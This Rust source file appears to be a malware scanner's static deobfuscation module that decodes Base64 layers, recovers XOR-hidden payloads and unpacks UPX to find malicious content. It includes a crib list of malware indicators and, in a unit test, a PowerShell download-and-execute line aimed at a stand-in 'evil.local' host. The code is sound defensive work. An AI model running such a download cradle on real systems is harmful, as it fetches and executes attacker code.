use base64::engine::general_purpose::STANDARD as BASE64_STANDARD;
use base64::Engine;

const MAX_DEOBFUSCATION_BUFFER: usize = 512 * 1024; // 512 KB cap to keep RAM footprint minimal

#[derive(Debug, Clone)]
pub struct DecodedArtifact {
    pub method: String,
    pub payload: Vec<u8>,
}

const KNOWN_CRIBS: &[&[u8]] = &[
    b"MZ\x90\x00",
    b"PE\0\0",
    b"VirtualAlloc",
    b"powershell",
    b"Invoke-Expression",
    b"DownloadString",
    b"SENTINEL-TEST-SIGNATURE",
    b"http://",
    b"https://",
    b"X5O!P%@AP",
];

fn is_base64_byte(b: u8) -> bool {
    b.is_ascii_alphanumeric() || b == b'+' || b == b'/' || b == b'='
}

/// Normalizes UTF-16LE decoded PowerShell buffers into compact ASCII/UTF-8 so YARA-X and AMSI match cleanly.
pub fn normalize_utf16le_if_applicable(bytes: &[u8]) -> Option<Vec<u8>> {
    if bytes.len() < 8 || bytes.len() % 2 != 0 {
        return None;
    }
    let zeros_at_odd = bytes.iter().skip(1).step_by(2).filter(|&&b| b == 0).count();
    let pairs = bytes.len() / 2;
    if zeros_at_odd * 10 >= pairs * 7 {
        let u16s: Vec<u16> = bytes
            .chunks_exact(2)
            .map(|c| u16::from_le_bytes([c[0], c[1]]))
            .collect();
        return Some(String::from_utf16_lossy(&u16s).into_bytes());
    }
    None
}

/// Extracts and recursively decodes Base64 blobs (up to `max_layers`, bounded to 512 KB).
pub fn decode_multilayer_base64(input: &[u8], max_layers: usize) -> Vec<DecodedArtifact> {
    let mut results = Vec::new();
    let bounded = &input[..input.len().min(MAX_DEOBFUSCATION_BUFFER)];

    let mut frontier: Vec<(usize, Vec<u8>)> = vec![(0, bounded.to_vec())];
    while let Some((layer, buf)) = frontier.pop() {
        if layer >= max_layers {
            continue;
        }
        let mut i = 0;
        while i < buf.len() {
            if is_base64_byte(buf[i]) {
                let start = i;
                while i < buf.len() && is_base64_byte(buf[i]) {
                    i += 1;
                }
                let run = &buf[start..i];
                if run.len() >= 24 && run.len() <= MAX_DEOBFUSCATION_BUFFER {
                    if let Ok(decoded) = BASE64_STANDARD.decode(run) {
                        if !decoded.is_empty() {
                            let normalized = normalize_utf16le_if_applicable(&decoded).unwrap_or(decoded);
                            let method = format!("Base64_Layer_{}", layer + 1);
                            results.push(DecodedArtifact {
                                method,
                                payload: normalized.clone(),
                            });
                            if layer + 1 < max_layers && results.len() < 16 {
                                frontier.push((layer + 1, normalized));
                            }
                        }
                    }
                }
            } else {
                i += 1;
            }
        }
    }

    results
}

fn contains_known_crib(data: &[u8]) -> bool {
    KNOWN_CRIBS.iter().any(|crib| {
        data.windows(crib.len())
            .any(|w| w.eq_ignore_ascii_case(crib))
    })
}

/// Fast crib-assisted single-byte and 2/4-byte rolling XOR recovery for suspicious blobs/overlays.
pub fn recover_xor_payloads(input: &[u8]) -> Vec<DecodedArtifact> {
    let mut results = Vec::new();
    let slice = &input[..input.len().min(MAX_DEOBFUSCATION_BUFFER)];
    if slice.len() < 16 {
        return results;
    }

    // 1. Single-byte XOR recovery (skip 0x00 identity)
    // First compute candidate keys directly from common crib first-bytes or scan 1..=255 over bounded slice
    let probe_len = slice.len().min(4096);
    for key in 1u8..=255 {
        let mut probe = Vec::with_capacity(probe_len);
        for &b in &slice[..probe_len] {
            probe.push(b ^ key);
        }
        if contains_known_crib(&probe) {
            let full: Vec<u8> = slice.iter().map(|&b| b ^ key).collect();
            results.push(DecodedArtifact {
                method: format!("SingleByte_XOR_0x{key:02X}"),
                payload: full,
            });
            if results.len() >= 4 {
                return results;
            }
        }
    }

    // 2. Multi-byte rolling XOR recovery via crib-derived 4-byte key checks.
    // Require crib.len() >= 8 so at least 4 redundant key-verification bytes prevent 100% false-positive matches.
    for &crib in KNOWN_CRIBS {
        if crib.len() < 8 || slice.len() < crib.len() {
            continue;
        }
        for pos in 0..=(slice.len().min(8192) - crib.len()) {
            let key4 = [
                slice[pos + ((4 - (pos % 4)) % 4)] ^ crib[(4 - (pos % 4)) % 4],
                slice[pos + ((5 - (pos % 4)) % 4)] ^ crib[(5 - (pos % 4)) % 4],
                slice[pos + ((6 - (pos % 4)) % 4)] ^ crib[(6 - (pos % 4)) % 4],
                slice[pos + ((7 - (pos % 4)) % 4)] ^ crib[(7 - (pos % 4)) % 4],
            ];
            if key4 == [0, 0, 0, 0]
                || (key4[0] == key4[1] && key4[1] == key4[2] && key4[2] == key4[3])
            {
                continue;
            }
            let matches_crib = crib.iter().enumerate().all(|(j, &cb)| {
                (slice[pos + j] ^ key4[(pos + j) % 4]) == cb
            });
            if matches_crib {
                let decoded: Vec<u8> = slice
                    .iter()
                    .enumerate()
                    .map(|(idx, &b)| b ^ key4[idx % 4])
                    .collect();
                results.push(DecodedArtifact {
                    method: format!(
                        "Rolling_XOR_{:02X}{:02X}{:02X}{:02X}",
                        key4[0], key4[1], key4[2], key4[3]
                    ),
                    payload: decoded,
                });
                if results.len() >= 4 {
                    return results;
                }
                break;
            }
        }
    }

    results
}

/// Minimal UPX NRV2B / stub unpacker for static pre-scan inspection.
/// Handles standard NRV2B compressed blocks (`NRV2B` marker / UPX! header) as well as overlay extraction.
pub fn unpack_upx_or_stub(input: &[u8]) -> Option<DecodedArtifact> {
    let has_upx = input.windows(4).take(4096).any(|w| w == b"UPX!" || w == b"UPX0" || w == b"UPX1");
    if !has_upx {
        return None;
    }

    // Look for embedded NRV2B payload marker (`NRV2B\0` + 4-byte unpacked len + compressed stream)
    if let Some(pos) = input.windows(6).position(|w| w == b"NRV2B\0") {
        let hdr_start = pos + 6;
        if hdr_start + 4 <= input.len() {
            let expected_len = u32::from_le_bytes(
                input[hdr_start..hdr_start + 4].try_into().unwrap_or([0; 4]),
            ) as usize;
            if expected_len > 0 && expected_len <= MAX_DEOBFUSCATION_BUFFER {
                if let Some(unpacked) = decompress_nrv2b(&input[hdr_start + 4..], expected_len) {
                    return Some(DecodedArtifact {
                        method: "UPX_NRV2B_Unpacked".into(),
                        payload: unpacked,
                    });
                }
            }
        }
    }

    // Fallback: extract embedded PE or post-stub payload inside UPX1 / overlay if present
    for (idx, win) in input.windows(2).enumerate().skip(0x200) {
        if win == b"MZ" && idx + 0x40 <= input.len() {
            let lfa = u32::from_le_bytes(input[idx + 0x3C..idx + 0x40].try_into().unwrap_or([0; 4])) as usize;
            if idx + lfa + 4 <= input.len() && &input[idx + lfa..idx + lfa + 4] == b"PE\0\0" {
                let end = input.len().min(idx + MAX_DEOBFUSCATION_BUFFER);
                return Some(DecodedArtifact {
                    method: "UPX_Stub_Embedded_PE".into(),
                    payload: input[idx..end].to_vec(),
                });
            }
        }
    }

    None
}

/// Lightweight NRV2B bit-stream decompressor (used by UPX) with strict output bounds.
pub fn decompress_nrv2b(src: &[u8], max_out: usize) -> Option<Vec<u8>> {
    let mut out = Vec::with_capacity(max_out.min(MAX_DEOBFUSCATION_BUFFER));
    let mut si = 0usize;
    let mut bb = 0u32;
    let mut bc = 0u32;
    let mut last_m_off = 1usize;

    #[inline]
    fn getbit(s: &[u8], si: &mut usize, bb: &mut u32, bc: &mut u32) -> Option<u32> {
        if *bc == 0 {
            if *si >= s.len() {
                return None;
            }
            *bb = s[*si] as u32;
            *si += 1;
            *bc = 8;
        }
        *bc -= 1;
        Some((*bb >> *bc) & 1)
    }

    while out.len() < max_out {
        let Some(bit) = getbit(src, &mut si, &mut bb, &mut bc) else {
            break;
        };
        if bit == 1 {
            if si >= src.len() {
                break;
            }
            out.push(src[si]);
            si += 1;
            continue;
        }

        let mut m_off = 1usize;
        loop {
            let b = getbit(src, &mut si, &mut bb, &mut bc)?;
            m_off = (m_off << 1) | (b as usize);
            if getbit(src, &mut si, &mut bb, &mut bc)? == 1 {
                break;
            }
            if m_off > 0x0100_0000 {
                return None;
            }
        }

        if m_off == 2 {
            m_off = last_m_off;
        } else {
            if si >= src.len() {
                return None;
            }
            m_off = ((m_off - 3) << 8) + (src[si] as usize);
            si += 1;
            if m_off == 0xFFFF_FFFF {
                break;
            }
            m_off += 1;
            last_m_off = m_off;
        }

        let mut m_len = getbit(src, &mut si, &mut bb, &mut bc)? as usize;
        m_len = (m_len << 1) | (getbit(src, &mut si, &mut bb, &mut bc)? as usize);
        if m_len == 0 {
            m_len = 1;
            loop {
                m_len = (m_len << 1) | (getbit(src, &mut si, &mut bb, &mut bc)? as usize);
                if getbit(src, &mut si, &mut bb, &mut bc)? == 1 {
                    break;
                }
                if m_len > max_out {
                    return None;
                }
            }
            m_len += 2;
        }
        if m_off > 0xD00 {
            m_len += 1;
        }
        m_len += 1;

        if m_off == 0 || m_off > out.len() {
            return None;
        }
        for _ in 0..m_len {
            if out.len() >= max_out {
                break;
            }
            let b = out[out.len() - m_off];
            out.push(b);
        }
    }

    Some(out)
}

/// Runs all static pre-scan decoders (UPX unpack, multi-layer Base64, XOR recovery) on a bounded file buffer.
pub fn run_pre_scan_deobfuscation(input: &[u8]) -> Vec<DecodedArtifact> {
    let mut artifacts = Vec::new();
    if let Some(upx) = unpack_upx_or_stub(input) {
        artifacts.push(upx);
    }
    artifacts.extend(decode_multilayer_base64(input, 3));
    artifacts.extend(recover_xor_payloads(input));
    artifacts
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_multilayer_base64_decode() {
        let inner = b"IEX (New-Object Net.WebClient).DownloadString('http://evil.local/p.ps1')";
        let layer1 = BASE64_STANDARD.encode(inner);
        let layer2 = BASE64_STANDARD.encode(layer1.as_bytes());
        let blob = format!("echo {layer2}");

        let decoded = decode_multilayer_base64(blob.as_bytes(), 3);
        assert!(decoded.iter().any(|d| d.payload.windows(14).any(|w| w == b"DownloadString")));
    }

    #[test]
    fn test_xor_single_and_rolling_recovery() {
        let plain = b"TEST PAYLOAD SENTINEL-TEST-SIGNATURE END";
        let single: Vec<u8> = plain.iter().map(|b| b ^ 0x5A).collect();
        let res1 = recover_xor_payloads(&single);
        assert!(res1.iter().any(|d| d.payload.windows(23).any(|w| w == b"SENTINEL-TEST-SIGNATURE")));

        let key = [0x13u8, 0x37, 0xCA, 0xFE];
        let rolling: Vec<u8> = plain.iter().enumerate().map(|(i, b)| b ^ key[i % 4]).collect();
        let res2 = recover_xor_payloads(&rolling);
        assert!(res2.iter().any(|d| d.payload.windows(23).any(|w| w == b"SENTINEL-TEST-SIGNATURE")));
    }
}
